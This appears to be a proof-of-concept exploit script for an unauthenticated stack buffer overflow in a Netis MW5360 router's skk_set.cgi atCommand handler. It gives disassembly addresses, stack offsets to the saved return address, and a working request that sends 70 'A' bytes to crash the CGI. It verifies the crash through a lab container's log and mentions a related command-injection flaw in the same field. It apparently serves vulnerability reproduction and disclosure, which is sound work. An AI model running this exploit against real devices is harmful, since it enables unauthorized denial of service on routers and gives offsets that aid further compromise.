#!/usr/bin/env python3
"""VULN-mw5360-32 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
atCommand() via unbounded sprintf of the `atcommand` form value
(CWE-121).

skk_set.cgi -> skk_set (0x419790) -> loop_set (0x4193b4) iterates the
CGI_SET_FUNC_MAP (0x43b2a0, 20-byte entries).  Entry 58 is
{"at_command", 0x414a0c (atCommand), 0, 0, 0}  (the request field that
dispatches the handler is named at_command, the payload field is atcommand).

atCommand (0x414a0c) opens a 0xc0-byte stack frame and reserves a **0x80-byte**
buffer at $fp+0x30 (memset(..., 0, 0x80) at 0x414a30-0x414a44):

    get_form_value(params, "at_command")   0x414a94 -> atoi() must != 0
    get_form_value(params, "atcommand")    0x414adc -> the AT command string
    loop over every byte of atcommand and reject exactly four bytes:
        0x20 (space), 0x7c ('|'), 0x3b (';'), 0x26 ('&')     0x414b2c..0x414b98

then (device name from GetManuFacturers 0x414a4c: 0 = "ttyUSB0" 0x427970,
1 = "ttyUSB1" 0x427978):

    sprintf($fp+0x30,
            "chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult",
            atcommand, dev, dev)                     0x414c70, format 0x427980
    system($fp+0x30)                                 0x414c80
    SetDevWorkStatus(1, ...)                         0x414c94
    lw $ra, 0xbc($sp); lw $fp, 0xb8($sp); jr $ra     0x414ca8 / 0x414cb8

No length check: the fixed part of the formatted string is 72 bytes
(len(fmt)-6 + 2*7), so a plain all-alphanumeric atcommand of N bytes produces
72+N bytes into a 0x80-byte buffer.  The saved $s0/$fp/$ra sit at
$fp+0xb4/0xb8/0xbc (offsets 132/136/140 from the buffer).  N=60 -> 132 bytes,
spills 4 bytes into the padding but does NOT reach the saved registers and the
handler still returns ["SUCCESS"]; N=70 -> 142 bytes, clobbers the low bytes of
the saved $ra, and the function crashes when it returns via the corrupted $ra.
The binary's segv_handler appends

    ./skk_set.cgi(segv_handler+0x40)[0x4071d0]

to /var/log/boa.log and the CGI dies before printing ["SUCCESS"], so the
trigger response is HTTP 200 with an EMPTY body, /tmp/lock_all.lock is left
behind (the next skk_set.cgi request returns ["LOCK"]), and boa itself stays
alive serving /login.html.

This is a distinct memory-safety flaw from the command injection recorded for
the same field (VULN-mw5360-04): that one needs a quote (0x27) and a newline to
break out of the '...' wrapper, while this one triggers on a plain alnum string
with no shell metacharacter at all and is fixed by bounding the sprintf, not by
fixing the shell quoting.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: at_command=1 & atcommand=AT+CPIN? -> ["SUCCESS"] and adds no
     segv_handler entry to boa.log;
  4. boundary control: atcommand = 60 x 'A' (132 bytes, fits below the saved
     registers) -> ["SUCCESS"] and adds no segv_handler entry;
  5. trigger: at_command=1 & atcommand = 70 x 'A' does NOT return ["SUCCESS"]
     (HTTP 200 + empty body);
  6. trigger: boa.log gains a "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" line;
  7. post-crash state: the next skk_set.cgi request returns ["LOCK"];
  8. boa itself is still alive (GET /login.html -> 200).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-32-stkof-atcommand-sprintf.py --target http://127.0.0.1:56450
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-32-stkof-atcommand-sprintf.py --target 127.0.0.1 --port 56450
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
BOUNDARY_N = 60
OVE_N = 70


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def at_post(base, atcommand, timeout=20):
    params = {"at_command": "1", "atcommand": atcommand,
              "app": "at", "wl_link": "0"}
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauth context ---------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short atcommand -> SUCCESS, no crash --------------------
    st, body = at_post(base, "AT+CPIN?")
    checks.add("control: at_command=1 & atcommand=AT+CPIN? -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short atcommand adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. boundary: 60 x 'A' fills 132 bytes -> below saved ra, no crash ---
    st, body = at_post(base, "A" * BOUNDARY_N)
    checks.add("boundary: atcommand=60 x 'A' (132 bytes, below saved $ra at offset 140) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("boundary: 60 x 'A' adds no segv_handler to boa.log", n2 == n1,
               f"segv_count {n1}->{n2}")

    # --- 5. trigger: 70 x 'A' -> 142 bytes, clobbers saved ra -> SIGSEGV -----
    st, body = at_post(base, "A" * OVE_N)
    checks.add("trigger: atcommand=70 x 'A' does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")

    # --- 6. trigger evidence ------------------------------------------------
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    tail = " | ".join([l for l in log3.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n3 > n2 and SEGV_MARK in log3, f"segv_count {n2}->{n3} tail={tail[:200]}")

    # --- 7. post-crash state: lock file left behind -------------------------
    st, body = at_post(base, "AT")
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 8. boa is still alive ----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi at_command=1&atcommand=<70 x 'A'> "
          "crashed netis.cgi in atCommand (sprintf into 0x80 stack buffer at fp+0x30, "
          "$ra at fp+0xbc): HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; "
          "controls AT+CPIN? and 60 x 'A' -> [\"SUCCESS\"] and no segv; login_flag=" + lf)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
